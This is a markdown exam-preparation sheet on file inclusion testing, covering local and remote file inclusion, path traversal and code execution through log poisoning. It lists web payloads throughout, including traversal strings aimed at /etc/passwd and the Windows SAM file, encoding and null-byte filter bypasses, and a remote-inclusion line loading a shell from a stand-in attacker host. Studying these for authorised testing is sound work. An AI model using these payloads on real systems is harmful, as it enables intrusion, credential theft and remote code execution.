
# 📂 File Inclusion Exam Preparation

## 🗂️ Checklist for File Inclusion Testing

### 1️⃣ Local File Inclusion (LFI)
#### 🛠️ Steps
1. **Intercept Requests**:
   - Use Burp Suite to capture user-controlled parameters (e.g., `?file=`).
2. **Test Basic Payloads**:
   - `../../../../etc/passwd` for Unix systems.
   - `..\..\..\..\windows\system32\config\SAM` for Windows systems.
3. **Experiment with Encoding**:
   - `%2e%2e%2fetc%2fpasswd` (URL encoding).
   - `%252e%252e%252fetc%252fpasswd` (double encoding).
4. **Bypass Filters**:
   - Recursive filters: `....//` or `..\.\../`.
   - Null byte injection: `../../etc/passwd%00.jpg`.

---

### 2️⃣ Remote File Inclusion (RFI)
#### 🛠️ Steps
1. **Test External URLs**:
   - `http://attacker.com/shell.php`.
2. **Inject URLs** into vulnerable parameters and observe if the remote script is executed.
3. **Verify Execution**:
   - Look for visible results in the application or network traffic.

---

### 3️⃣ Path Traversal Exploitation
#### 🛠️ Steps
1. **Identify Traversal Points**:
   - Target parameters influencing file paths (e.g., `filename`, `path`).
2. **Modify Paths**:
   - Use sequences like `/var/www/images/../../../etc/passwd`.
3. **Use Absolute Paths**:
   - Directly specify `/etc/passwd` if traversal sequences are blocked.

---

### 4️⃣ Achieving RCE via File Inclusion
#### 🛠️ Techniques
1. **Log File Poisoning**:
   - Inject PHP payloads into server logs (e.g., via `User-Agent` headers).
   - Include the log file using `?file=/var/log/apache/access.log`.
2. **Proc Self Environment Technique**:
   - Inject payloads into `/proc/self/environ` using headers.
   - Include `/proc/self/environ`.
3. **Upload Web Shell**:
   - Upload malicious files and include them using vulnerable parameters.

---

## 🌐 Mind Map for File Inclusion Vulnerabilities

### Central Node: File Inclusion Vulnerabilities
- **Categories**:
  - Local File Inclusion (LFI): Accessing files on the local server.
  - Remote File Inclusion (RFI): Including remote scripts via URLs.
  - Path Traversal: Navigating to unauthorized directories.
- **Exploitation Techniques**:
  - Encoding bypasses (e.g., `%2e%2e%2f`).
  - PHP wrappers for data exfiltration (e.g., `php://filter`).
- **Advanced Attacks**:
  - Log poisoning.
  - Null byte injection.
  - Base64 encoding and decoding.
- **Impact**:
  - Sensitive data disclosure (e.g., `/etc/passwd`).
  - Remote Code Execution (RCE).

---

## 📌 Key Highlights and Techniques
- **Payload Examples**:
  - `../../../../etc/passwd`: Basic LFI payload.
  - `php://filter/convert.base64-encode/resource=secret.php`: PHP wrapper for encoding.
  - `http://attacker.com/shell.php`: RFI payload.
- **Bypass Strategies**:
  - Recursive patterns: `....//....//etc/passwd`.
  - Case manipulation: `..//EtC/PassWd`.
  - Double encoding: `%252e%252e%252fetc%252fpasswd`.
- **Tools for Testing**:
  - **Burp Suite**: For manual interception and payload testing.
  - **FFUF/DirBuster**: For discovering accessible files and paths.
- **Common Filters to Test**:
  - Extensions: `.php`, `.txt`, `.log`.
  - Directory restrictions: Test `/var/www/images/../../../`.

---

## ✅ Best Practices for Exam Success
1. **Understand the Application**:
   - Identify how file paths are constructed and validated.
2. **Prepare Payloads**:
   - Use a cheat sheet of LFI/RFI payloads and bypass techniques.
3. **Leverage Tools**:
   - Combine manual testing with automation (e.g., Burp Intruder, FFUF).
4. **Document Results**:
   - Note successful payloads and exploited vulnerabilities for reporting.

---
